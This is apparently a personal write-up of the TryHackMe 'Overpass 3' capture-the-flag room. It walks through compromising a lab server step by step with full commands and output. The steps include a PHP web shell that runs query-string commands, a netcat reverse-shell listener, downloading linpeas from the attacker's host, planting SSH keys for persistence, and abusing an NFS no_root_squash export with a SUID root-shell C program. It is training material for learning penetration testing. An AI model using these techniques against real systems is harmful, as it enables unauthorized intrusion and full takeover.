---
layout: default
title: "TryHackMe: Overpass 3 - Hosting Writeup"
date: 2026-12-12 12:00:00 +0100
categories: [CTF, TryHackMe]
tags: [subdomain_enumeration, ssh_port_forwarding, nfs_mount]
---

# Overpass 3 - Hosting (Medium) - TryHackMe Walkthrough

Overpass 3 - Hosting is a medium room available on [TryHackMe](https://tryhackme.com/room/overpass3hosting). The machine requires a basic understanding of subdomain enumeration, SSH port forwarding and NFS mounts.

# Enumeration

I started the enumeration phase with a network port scan using `rustscan`.

```
# forgot to copy the outputtttt sorry
# open ports are 21, 22, 80.
```

## FTP (21)

Anonymous access on the ftp service did not work.

```
┌──(giu㉿kali)-[~/Downloads/machine]
└─$ ftp anonymous@$TARGET        
Connected to 10.113.185.133.
220 (vsFTPd 3.0.3)
331 Please specify the password.
Password: 
530 Login incorrect.
ftp: Login failed
ftp> exit
221 Goodbye.
```

## HTTP (80)

The web application showed what seemed a possible users leak into the landing page.

![image.png](/assets/images/thm-overpass3/image.png)

I saved those usernames in case could be useful later.

```
┌──(giu㉿kali)-[~/Downloads/machine]
└─$ nano usernames.txt
                                                                                                                                                                              
┌──(giu㉿kali)-[~/Downloads/machine]
└─$ cat usernames.txt           
paradox
elf
MuirlandOracle
muir
NinjaJc01
james
```

I started a directory bruteforce and found an interesting `/backups` endpoint with a zip file.

```
┌──(giu㉿kali)-[~/Downloads/machine]
└─$ feroxbuster --url http://10.113.185.133 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
                                                                                                                                                                              
 ___  ___  __   __     __      __         __   ___
|__  |__  |__) |__) | /  `    /  \ \_/ | |  \ |__
|    |___ |  \ |  \ | \__,    \__/ / \ | |__/ |___
by Ben "epi" Risher 🤓                 ver: 2.14.0
───────────────────────────┬──────────────────────
 🎯  Target Url            │ http://10.113.185.133/
 🚩  In-Scope Url          │ 10.113.185.133
 🚀  Threads               │ 50
 📖  Wordlist              │ /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
 👌  Status Codes          │ All Status Codes!
 💥  Timeout (secs)        │ 7
 🦡  User-Agent            │ feroxbuster/2.14.0
 💉  Config File           │ /etc/feroxbuster/ferox-config.toml
 🔎  Extract Links         │ true
 🏁  HTTP methods          │ [GET]
 🔃  Recursion Depth       │ 4
───────────────────────────┴──────────────────────
 🏁  Press [ENTER] to use the Scan Management Menu™
──────────────────────────────────────────────────
403      GET        9l       24w        -c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
404      GET        7l       24w        -c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
200      GET       40l       69w      576c http://10.113.185.133/main.css
200      GET       73l      182w     2511c http://10.113.185.133/overpass.svg
200      GET      219l     1448w   117566c http://10.113.185.133/hallway.jpg
200      GET       37l      217w     1770c http://10.113.185.133/
301      GET        7l       20w      238c http://10.113.185.133/backups => http://10.113.185.133/backups/
200      GET       68l      348w    23951c http://10.113.185.133/backups/backup.zip
...
```

The backup folder contained a PGP private key and an Excel file encrypted with PGP.

```
┌──(giu㉿kali)-[~/Downloads/machine]
└─$ wget http://10.113.185.133/backups/backup.zip
--2026-12-12 07:36:49--  http://10.113.185.133/backups/backup.zip
Connecting to 10.113.185.133:80... connected.
HTTP request sent, awaiting response... 200 OK
Length: 13353 (13K) [application/zip]
Saving to: ‘backup.zip’

backup.zip                                  100%[=========================================================================================>]  13.04K  --.-KB/s    in 0.04s   

2026-12-12 07:36:49 (340 KB/s) - ‘backup.zip’ saved [13353/13353]

                                                                                                                                                                              
┌──(giu㉿kali)-[~/Downloads/machine]
└─$ unzip backup.zip      
Archive:  backup.zip
 extracting: CustomerDetails.xlsx.gpg  
  inflating: priv.key                
                                                                                                                                                                              
┌──(giu㉿kali)-[~/Downloads/machine]
└─$ ls -la
total 68
drwxrwxr-x 2 giu giu  4096 Dec 12 07:36 .
drwxr-xr-x 3 giu giu  4096 Dec 11 04:51 ..
-rw-rw-r-- 1 giu giu 13353 Nov  8  2020 backup.zip
-rw-rw-r-- 1 giu giu 10366 Nov  8  2020 CustomerDetails.xlsx.gpg
-rw-rw-r-- 1 giu giu 28608 Dec 12 07:35 ferox-http_10_113_185_133_-1797082549.state
-rw------- 1 giu giu  3522 Nov  8  2020 priv.key

┌──(giu㉿kali)-[~/Downloads/machine]
└─$ cat priv.key      
-----BEGIN PGP PRIVATE KEY BLOCK-----

lQOYBF+oX7cBCADhibQ/m0CUX0DKreNOMaBiG6YNrkaRd5XKFfZ8cO+JbE57Yuao
...
=mr8q
-----END PGP PRIVATE KEY BLOCK-----

┌──(giu㉿kali)-[~/Downloads/machine]
└─$ file CustomerDetails.xlsx.gpg                                                                          
CustomerDetails.xlsx.gpg: PGP RSA encrypted session key - keyid: 9E86A1C6 3FB96335 RSA (Encrypt or Sign) 2048b
```

I tried to decrypt the customers file using the private key, but discovered that it was expired long ago.

```
┌──(giu㉿kali)-[~/Downloads/machine]
└─$ gpg --import priv.key 
gpg: /home/giu/.gnupg/trustdb.gpg: trustdb created
gpg: key C9AE71AB3180BC08: public key "Paradox <paradox@overpass.thm>" imported
gpg: key C9AE71AB3180BC08: secret key imported
gpg: Total number processed: 1
gpg:               imported: 1
gpg:       secret keys read: 1
gpg:   secret keys imported: 1
                                                                                                                                                                              
┌──(giu㉿kali)-[~/Downloads/machine]
└─$ gpg --output CustomerDetails.xlsx --decrypt CustomerDetails.xlsx.gpg
gpg: encrypted with rsa2048 key, ID 9E86A1C63FB96335, created 2020-11-08
      "Paradox <paradox@overpass.thm>"
gpg: Note: secret key 9E86A1C63FB96335 expired at Tue 08 Nov 2022 03:14:31 PM CST
```

Luckily, an expired key can still be used to decrypt files encrypted with it.

```
┌──(giu㉿kali)-[~/Downloads/machine]
└─$ gpg --output CustomerDetails.xlsx --decrypt CustomerDetails.xlsx.gpg
gpg: encrypted with rsa2048 key, ID 9E86A1C63FB96335, created 2020-11-08
      "Paradox <paradox@overpass.thm>"
gpg: Note: secret key 9E86A1C63FB96335 expired at Tue 08 Nov 2022 03:14:31 PM CST
```

I opened the Excel file and got 3 pairs of possibly valid credentials.

![image.png](/assets/images/thm-overpass3/image%201.png)

I tried the credentials on ssh, but did not work.

```
┌──(giu㉿kali)-[~/Downloads/machine]
└─$ ssh paradox@$TARGET                           
The authenticity of host '10.113.185.133 (10.113.185.133)' can't be established.
ED25519 key fingerprint is: SHA256:18WMJxDadr79jI/eHKaMMLgRKWSOMUxtNLFbBJjVKrg
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '10.113.185.133' (ED25519) to the list of known hosts.
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
paradox@10.113.185.133: Permission denied (publickey,gssapi-keyex,gssapi-with-mic).
                                                                                                                                                                              
┌──(giu㉿kali)-[~/Downloads/machine]
└─$ ssh 0day@$TARGET 
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
0day@10.113.185.133's password: 
Permission denied, please try again.
0day@10.113.185.133's password: 

                                                                                                                                                                              
┌──(giu㉿kali)-[~/Downloads/machine]
└─$ ssh muirlandoracle@$TARGET 
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
muirlandoracle@10.113.185.133's password: 
Permission denied, please try again.
muirlandoracle@10.113.185.133's password:
```

I moved to ftp, and got an access only for `paradox` user.

```
┌──(giu㉿kali)-[~/Downloads/machine]
└─$ ftp paradox@$TARGET     
Connected to 10.113.185.133.
220 (vsFTPd 3.0.3)
331 Please specify the password.
Password: 
230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.
ftp> ls
229 Entering Extended Passive Mode (|||6382|)
150 Here comes the directory listing.
drwxr-xr-x    2 48       48             24 Nov 08  2020 backups
-rw-r--r--    1 0        0           65591 Nov 17  2020 hallway.jpg
-rw-r--r--    1 0        0            1770 Nov 17  2020 index.html
-rw-r--r--    1 0        0             576 Nov 17  2020 main.css
-rw-r--r--    1 0        0            2511 Nov 17  2020 overpass.svg
226 Directory send OK.
```

The ftp was listing the exact files used by the web server. In addition, the compromised user had 777 (Unix style) permission on the root folder, meaning I could read, write and upload files in that ftp folder.

```
ftp> ls -la
229 Entering Extended Passive Mode (|||24596|)
150 Here comes the directory listing.
drwxrwxrwx    3 48       48             94 Nov 17  2020 .
drwxrwxrwx    3 48       48             94 Nov 17  2020 ..
drwxr-xr-x    2 48       48             24 Nov 08  2020 backups
-rw-r--r--    1 0        0           65591 Nov 17  2020 hallway.jpg
-rw-r--r--    1 0        0            1770 Nov 17  2020 index.html
-rw-r--r--    1 0        0             576 Nov 17  2020 main.css
-rw-r--r--    1 0        0            2511 Nov 17  2020 overpass.svg
226 Directory send OK.
```

To confirm the idea that files were also serve via Apache, I tried to upload a simple text file into the ftp and retrieve it from the web server and it worked.

```
┌──(giu㉿kali)-[~/Downloads/machine]
└─$ echo 'yo' > test.txt                                         
```

```
ftp> put test.txt 
local: test.txt remote: test.txt
229 Entering Extended Passive Mode (|||24536|)
150 Ok to send data.
100% |*********************************************************************************************************************************|     3       53.26 KiB/s    00:00 ETA
226 Transfer complete.
3 bytes sent in 00:00 (0.03 KiB/s)
```

```
┌──(giu㉿kali)-[~/Downloads/machine]
└─$ curl http://$TARGET/test.txt                                    
yo
```

# Exploitation

The web server did not show any sign of PHP usage, but I tried anyway to upload a PHP shell and it worked.

```
<html>
<body>
<form method="GET" name="<?php echo basename($_SERVER['PHP_SELF']); ?>">
<input type="TEXT" name="cmd" id="cmd" size="80">
<input type="SUBMIT" value="Execute">
</form>
<pre>
<?php
    if(isset($_GET['cmd']))
    {
        system($_GET['cmd']);
    }
?>
</pre>
</body>
<script>document.getElementById("cmd").focus();</script>
</html>
```

![image.png](/assets/images/thm-overpass3/image%202.png)

# Initial Access

I started a local listener on my Kali machine and got an initial access into the target machine.

```
┌──(giu㉿kali)-[~/Downloads/machine]
└─$ nc -nvlp 4444     
listening on [any] 4444 ...
connect to [192.168.130.105] from (UNKNOWN) [10.113.185.133] 45858
sh: cannot set terminal process group (887): Inappropriate ioctl for device
sh: no job control in this shell
sh-4.4$ whoami
whoami
apache
sh-4.4$
```

After stabilizing the shell I got the web flag.

```
bash-4.4$ env
USER=apache
PWD=/home
HOME=/usr/share/httpd
TERM=xterm-256color
SHLVL=4
_=/usr/bin/env
OLDPWD=/var/www/html
bash-4.4$ cd /usr/share/httpd/
bash-4.4$ ls
error  icons  noindex  web.flag
bash-4.4$ cat web.flag 
thm{REDACTED}
bash-4.4$
```

# PrivEsc

## Paradox

I tried to use the same ftp password for `paradox` user and successfully upgraded my shell.

```
bash-4.4$ su paradox
Password: 
[paradox@ip-10-113-185-133 /]$ cd /home/paradox/
[paradox@ip-10-113-185-133 ~]$ ls
backup.zip  CustomerDetails.xlsx  CustomerDetails.xlsx.gpg  priv.key
[paradox@ip-10-113-185-133 ~]$
```

## James

After a long file system enumeration without any result, I decided to move to `linpeas` tool, which identified an interesting NFS mount with `no_root_squash` option.

```
[paradox@ip-10-113-185-133 tmp]$ curl http://192.168.130.105:8080/linpeas.sh -o linpeas.sh
  % Total    % Received % Xferd  Average Speed   Time    Time     Time  Current
                                 Dload  Upload   Total   Spent    Left  Speed
100 1783k  100 1783k    0     0  4768k      0 --:--:-- --:--:-- --:--:-- 4768k
[paradox@ip-10-113-185-133 tmp]$ chmod +x linpeas.sh 
[paradox@ip-10-113-185-133 tmp]$ ./linpeas.sh
...

╔══════════╣ Analyzing NFS Exports Files (limit 70)
Connected NFS Mounts:                                                                                                                                                         
nfsd /proc/fs/nfsd nfsd rw,relatime 0 0
sunrpc /var/lib/nfs/rpc_pipefs rpc_pipefs rw,relatime 0 0
-rw-r--r--. 1 root root 54 Nov 18  2020 /etc/exports
/home/james *(rw,fsid=0,sync,no_root_squash,insecure)
...
```

The finding was confirmed by the `/etc/exports` file.

```
[paradox@ip-10-113-185-133 tmp]$ cat /etc/exports
/home/james *(rw,fsid=0,sync,no_root_squash,insecure)
```

<aside>
💡

`no_root_squash` disables NFS's default root squashing, allowing remote root users to create files owned by root in the exported directory. In other words, if I create a file in the exported directory as `root` from my local machine, its ownership remains `root` on the NFS server, since the root privileges are not mapped to an unprivileged user.

</aside>

The only problem now was that the mount was not exposed by the server. In fact, the initial network scan did not show any `nfs` or `rpcbind` port open.

```
┌──(giu㉿kali)-[~/Downloads/machine]
└─$ showmount -e $TARGET   
clnt_create: RPC: Unable to receive
```

So, `james` home directory was exported but not available from any external machine (including mine).

To resolve the problem, I used ssh port forwarding functionality to access the NFS port on the target server from my local machine.

First, I generated a pair of ssh keys for user `paradox`.

```
┌──(giu㉿kali)-[~/Downloads/machine]
└─$ ssh-keygen -f paradox
Generating public/private ed25519 key pair.
Enter passphrase for "paradox" (empty for no passphrase): 
Enter same passphrase again: 
Your identification has been saved in paradox
Your public key has been saved in paradox.pub
The key fingerprint is:
SHA256:ZmhvKwhcXcbjAOO89lDdsoHXWpmVXoiB6c8FK1mNvFc giu@kali
The key's randomart image is:
+--[ED25519 256]--+
|    o. . +.=.o   |
|   o ..oBo*++ E  |
|    o.o*=+*= o   |
|    .o.o=*o +    |
| . .+ o S+ o     |
|  o. + +  o      |
|   . .. o        |
|    . .. .       |
|       ..        |
+----[SHA256]-----+
                                                                                                                                                                              
┌──(giu㉿kali)-[~/Downloads/machine]
└─$ cat paradox.pub                            
ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOJ73biMeWA2ibQT/mAnZI6jaILpZ4sc0NiQ3q7m9uzj giu@kali
```

The, I inserted the public key into `authorized_key` file, to gain an easy ssh access to the target server.

```
[paradox@ip-10-113-185-133 tmp]$ cd /home/paradox/
[paradox@ip-10-113-185-133 ~]$ cd .ssh/
[paradox@ip-10-113-185-133 .ssh]$ ls
authorized_keys  id_rsa.pub
3biMeWA2ibQT/mAnZI6jaILpZ4sc0NiQ3q7m9uzj giu@kali' > authorizedkeys
[paradox@ip-10-113-185-133 .ssh]$ echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOJ73biMeWA2ibQT/mAnZI6jaILpZ4sc0NiQ3q7m9uzj giu@kali' > authorized_keys
[paradox@ip-10-113-185-133 .ssh]$ cat authorized_keys 
ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOJ73biMeWA2ibQT/mAnZI6jaILpZ4sc0NiQ3q7m9uzj giu@kali
```

```
┌──(giu㉿kali)-[~/Downloads/machine]
└─$ chmod 700 paradox
                                                                                                                                                                              
┌──(giu㉿kali)-[~/Downloads/machine]
└─$ ssh -i paradox paradox@$TARGET                
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
Last login: Sat Dec 12 14:11:56 2026
[paradox@ip-10-113-185-133 ~]$
```

I forwarded the NFS port to my local Kali, in order to make it accessible from my localhost.

```
┌──(giu㉿kali)-[~/Downloads/machine]
└─$ ssh -i paradox -L 2049:localhost:2049 paradox@$TARGET
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
Last login: Sat Dec 12 14:46:05 2026 from 192.168.130.105
[paradox@ip-10-113-185-133 ~]$
```

Lastly, in another terminal window (keeping the ssh connection alive) I mounted the `james` user home folder and got the user flag.

```
┌──(giu㉿kali)-[~/Downloads/machine]
└─$ sudo mkdir -p james                                         
[sudo] password for giu: 
                                                                                                                                                                              
┌──(giu㉿kali)-[~/Downloads/machine]
└─$ sudo mount -t nfs localhost:/ james     
                                                                                                                                                                              
┌──(giu㉿kali)-[~/Downloads/machine]
└─$ cd james     
                                                                                                                                                                              
┌──(giu㉿kali)-[~/Downloads/machine/james]
└─$ ls
user.flag
                                                                                                                                                                              
┌──(giu㉿kali)-[~/Downloads/machine/james]
└─$ cat user.flag 
thm{REDACTED}
```

To maintain an access as user `james`, I again used `authorized_keys` file from his `.ssh` folder. So, I generated another key pair for `james` and copied the public one into `authorized_keys`.

```
┌──(giu㉿kali)-[~/Downloads/machine]
└─$ ssh-keygen -f james-key
Generating public/private ed25519 key pair.
Enter passphrase for "james-key" (empty for no passphrase): 
Enter same passphrase again: 
Your identification has been saved in james-key
Your public key has been saved in james-key.pub
The key fingerprint is:
SHA256:hYne3HcUd2qZizgs4VkZ5RiDybTIsl2rDZGfpLLsBnU giu@kali
The key's randomart image is:
+--[ED25519 256]--+
|       o.o+.. . o|
|     . +++ B   *.|
|    . * B = . *  |
|    .=EX X . + . |
|   .o.= S = o o  |
|  .. o + . o .   |
|   .o . .        |
|   ..            |
|   ..            |
+----[SHA256]-----+
                                                                                                                                                                              
┌──(giu㉿kali)-[~/Downloads/machine]
└─$ cat james-key.pub       
ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIMzC+DKgpBI5xp6BhqorsHv/JVREiZfpscWt1SeK8kCT giu@kali
```

```
┌──(giu㉿kali)-[~/Downloads/machine/james]
└─$ cd .ssh      
                                                                                                                                                                              
┌──(giu㉿kali)-[~/Downloads/machine/james/.ssh]
└─$ ls    
authorized_keys  id_rsa  id_rsa.pub
                                                                                                                                                                              
┌──(giu㉿kali)-[~/Downloads/machine/james/.ssh]
└─$ echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIMzC+DKgpBI5xp6BhqorsHv/JVREiZfpscWt1SeK8kCT giu@kali' > authorized_keys
```

```
┌──(giu㉿kali)-[~/Downloads/machine]
└─$ chmod 700 james-key     
                                                                                                                                                                              
┌──(giu㉿kali)-[~/Downloads/machine]
└─$ ssh -i james-key james@$TARGET
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
Last login: Wed Nov 18 18:26:00 2020 from 192.168.170.145
[james@ip-10-113-185-133 ~]$
```

## Root

Now, to gain root access on the server, I exploited again the `no_root_squash` NFS vulnerability. This time, using my local `root` user to create a `shell` binary and setting SUID on it.

```
#include <unistd.h>
#include <sys/types.h>
#include <stdlib.h>

int main() {
	setgid(0);
	setuid(0);
	system("/bin/bash");
	return 0;
}
```

```
┌──(giu㉿kali)-[~/Downloads/machine/james]
└─$ sudo -i                            
[sudo] password for giu: 
┌──(root㉿kali)-[~]
└─# cd /home/giu/Downloads/machine/james                       
                                                                                                                                                                              
┌──(root㉿kali)-[/home/giu/Downloads/machine/james]
└─# nano shell.c
                                                                                                                                                                              
┌──(root㉿kali)-[/home/giu/Downloads/machine/james]
└─# gcc shell.c -static -o shell
                                                                                                                                                                              
┌──(root㉿kali)-[/home/giu/Downloads/machine/james]
└─# chmod +s shell
```

Because the file system is mounted with `no_root_squash` option, the SUID on `shell` binary is reflected into `james` home directory on the target server, so executing it led to a `root` shell.

```
[james@ip-10-113-185-133 ~]$ ls -la
total 784
drwx------. 3 james james    147 Dec 12 14:58 .
drwxr-xr-x. 4 root  root      34 Nov  8  2020 ..
lrwxrwxrwx. 1 root  root       9 Nov  8  2020 .bash_history -> /dev/null
-rw-r--r--. 1 james james     18 Nov  8  2019 .bash_logout
-rw-r--r--. 1 james james    141 Nov  8  2019 .bash_profile
-rw-r--r--. 1 james james    312 Nov  8  2019 .bashrc
-rw-r--r--  1 root  root     136 Dec 12 14:58 shell.c
-rwsr-sr-x  1 root  root  779680 Dec 12 14:58 shell
drwx------. 2 james james     61 Nov  8  2020 .ssh
-rw-------. 1 james james     38 Nov 17  2020 user.flag
[james@ip-10-113-185-133 ~]$ ./shell
[root@ip-10-113-185-133 ~]# whoami
root
[root@ip-10-113-185-133 ~]# cd /root/
[root@ip-10-113-185-133 root]# ls
root.flag
[root@ip-10-113-185-133 root]# cat root.flag 
thm{REDACTED}
[root@ip-10-113-185-133 root]#
```